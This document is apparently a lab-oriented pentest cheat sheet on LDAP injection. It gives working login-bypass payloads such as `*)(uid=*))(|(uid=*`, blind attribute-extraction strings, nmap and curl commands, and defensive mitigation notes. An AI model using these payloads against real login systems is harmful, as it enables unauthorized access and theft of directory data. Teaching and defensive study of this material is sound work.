 LDAP Injection

> [!TLDR]
> **WHEN:** A web application uses LDAP (Lightweight Directory Access Protocol) for authentication or user management, commonly seen in enterprise environments with Active Directory integration.
>
> **FLOW:** IDENTIFY LDAP AUTH → INJECT WILDCARDS (`*`, `|`, `&`) → BYPASS LOGIN / ENUMERATE → EXTRACT DIRECTORY DATA
>
> **PRIMARY CHECKS:** `*`, `(cn=*)`, `*)(uid=*))(|(uid=*`, `admin*`
>
> **GOAL:** Bypass authentication controls, enumerate directory structures, or extract sensitive user attributes by manipulating LDAP query logic.

---

## 🎯 OBJECTIVE

Exploit the improper sanitization of user input in LDAP queries. By injecting LDAP metacharacters, attackers can alter the query's logic to return true for any user, bypassing password checks, or blindly extract directory information character by character.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Service Discovery
nmap -p 389,636 -sV -sC <TARGET_IP>
# Look for: OpenLDAP, Active Directory, or generic LDAP services
```

## Manual

### Authentication Form Testing
Identify login portals that might be backed by LDAP (common in corporate portals, VPNs, or internal wikis).

```text
# Test basic wildcard injection in Username/Password fields
Username: *
Password: *

# Test partial wildcard
Username: admin*
Password: *

# Test logical OR injection
Username: *)(uid=*))(|(uid=*
Password: anything
```

> [!CHECK]  
> **Look for:**
> - Successful login with `*` or `admin*`.
> - Generic error messages like "Invalid credentials" vs. "User not found" (indicates query structure).
> - Application footers or source code revealing "Powered by [LDAP-backed CMS/Framework]".

---

# 🧭 02 — DECISION TREE

```text
                     LOGIN FORM IDENTIFIED
                          │
                          ▼
                 Test Basic Wildcard (*)
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Auth Bypassed   Test Logical Operators
              (Check Dashboard)  (|, &, () )
                    │           │
                    ▼           ▼
              Extract "Powered By"  Auth Bypassed?
              or Sensitive Data         │
                                       YES
                                        │
                                        ▼
                              Attempt Blind LDAP Injection
                              (Extract chars via True/False)
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Authentication Bypass

> [!WHEN]  
> The application constructs LDAP queries by directly concatenating user input without sanitization.

### THE VULNERABLE QUERY
```ldap
(&(objectClass=user)(uid=$username)(userPassword=$password))
```

### EXPLOIT
Inject payloads that close the current condition and append an always-true statement.

```ldap
# Payload 1: Simple Wildcard (Matches any user with any password)
Username: *
Password: *
# Resulting Query: (&(objectClass=user)(uid=*)(userPassword=*))

# Payload 2: Logical OR Injection (Closes current clause, adds true condition)
Username: *)(uid=*))(|(uid=*
Password: anything
# Resulting Query: (&(objectClass=user)(uid=*)(uid=*))(|(uid=*)(userPassword=anything))
```

---

## Attack Vector 2 — Blind LDAP Injection (Data Extraction)

> [!WHEN]  
> Authentication is bypassed or partially successful, but you need to extract specific attributes (e.g., passwords, emails) and the application only returns "Success" or "Failure".

### EXPLOIT
Use substring matching to guess characters one by one.

```ldap
# Test if the 'uid' starts with 'a'
Username: *)(uid=a*
Password: anything

# Test if the 'uid' starts with 'ad'
Username: *)(uid=ad*
Password: anything

# Advanced: Extracting specific attributes (e.g., mail)
# Payload tests if the first letter of the mail attribute is 'a'
Username: *)(mail=a*
Password: anything
```
*Automate this process using tools like `ldapsearch` or custom Python scripts to iterate through the alphabet and numbers.*

---

# 🧪 04 — VERIFICATION

After exploitation:

```bash
# 1. Check for successful authentication
# Look for dashboard access, session cookies, or "Welcome" messages.

# 2. Analyze Page Source / Footers
# Look for the "Powered by" text as required in HTB Academy labs.
curl -s http://<TARGET_IP>/dashboard | grep -i "powered by"
```

> [!SUCCESS]  
> You have successfully logged in without valid credentials, or the application reveals the underlying framework name post-bypass.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> LDAP injection is primarily a read-only or logic-bypass attack. However, avoid actions that might lock out accounts or trigger account lockout policies.

### Action
- Do not attempt to modify directory attributes unless explicitly scoped.
- Clear any test sessions or cookies generated during the assessment.

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
LDAP INJECTION WORKFLOW
│
├── Identify LDAP-backed login form
├── Test `*` in both Username and Password fields
├── If blocked, test logical operators: `*)(uid=*))(|(uid=*`
├── Upon bypass, check for "Powered by" or sensitive data exposure
└── If blind, automate character-by-character extraction using `*` wildcards
```

---

# ⚡ 07 — QUICK REFERENCE

| Goal | Payload |
|---|---|
| Basic Wildcard Bypass | `*` (in both fields) |
| Partial Match | `admin*` |
| Logical OR Injection | `*)(uid=*))(|(uid=*` |
| Attribute Extraction (Blind) | `*)(mail=a*` |
| Common LDAP Ports | `389` (LDAP), `636` (LDAPS), `3268` (Global Catalog) |
| Nmap LDAP Scripts | `nmap -p 389 --script ldap-search <TARGET>` |

---

# 🛡️ 08 — DEFENSIVE NOTES

| Attack Vector | Detection | Mitigation |
|---|---|---|
| Auth Bypass | Multiple failed logins followed by sudden success with anomalous usernames (e.g., `*`) | **Input Validation:** Strictly sanitize and reject LDAP metacharacters (`*`, `(`, `)`, `|`, `&`, `\`, `NUL`). |
| Data Extraction | High volume of similar, incremental login attempts (e.g., `a*`, `b*`, `c*`) | **Least Privilege:** The LDAP bind account should only have read access to necessary attributes, not the entire directory. |
| Query Manipulation | Anomalous LDAP query structures in server logs | **Proper Escaping:** Use framework-specific LDAP escaping functions (e.g., `ldap_escape()` in PHP) instead of manual concatenation. |

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **LDAP injection is the forgotten cousin of SQL injection.** While SQLi gets all the attention, LDAPi is equally devastating in enterprise environments, especially those tightly integrated with Active Directory. A single `*` can grant an attacker the keys to the corporate kingdom. Always test authentication forms with wildcard characters first.

> [!TLDR]  
> **1. Identify LDAP Auth → 2. Test `*` → 3. Escalate to Logical OR (`|`) if needed → 4. Extract Data / Verify Bypass.**

---
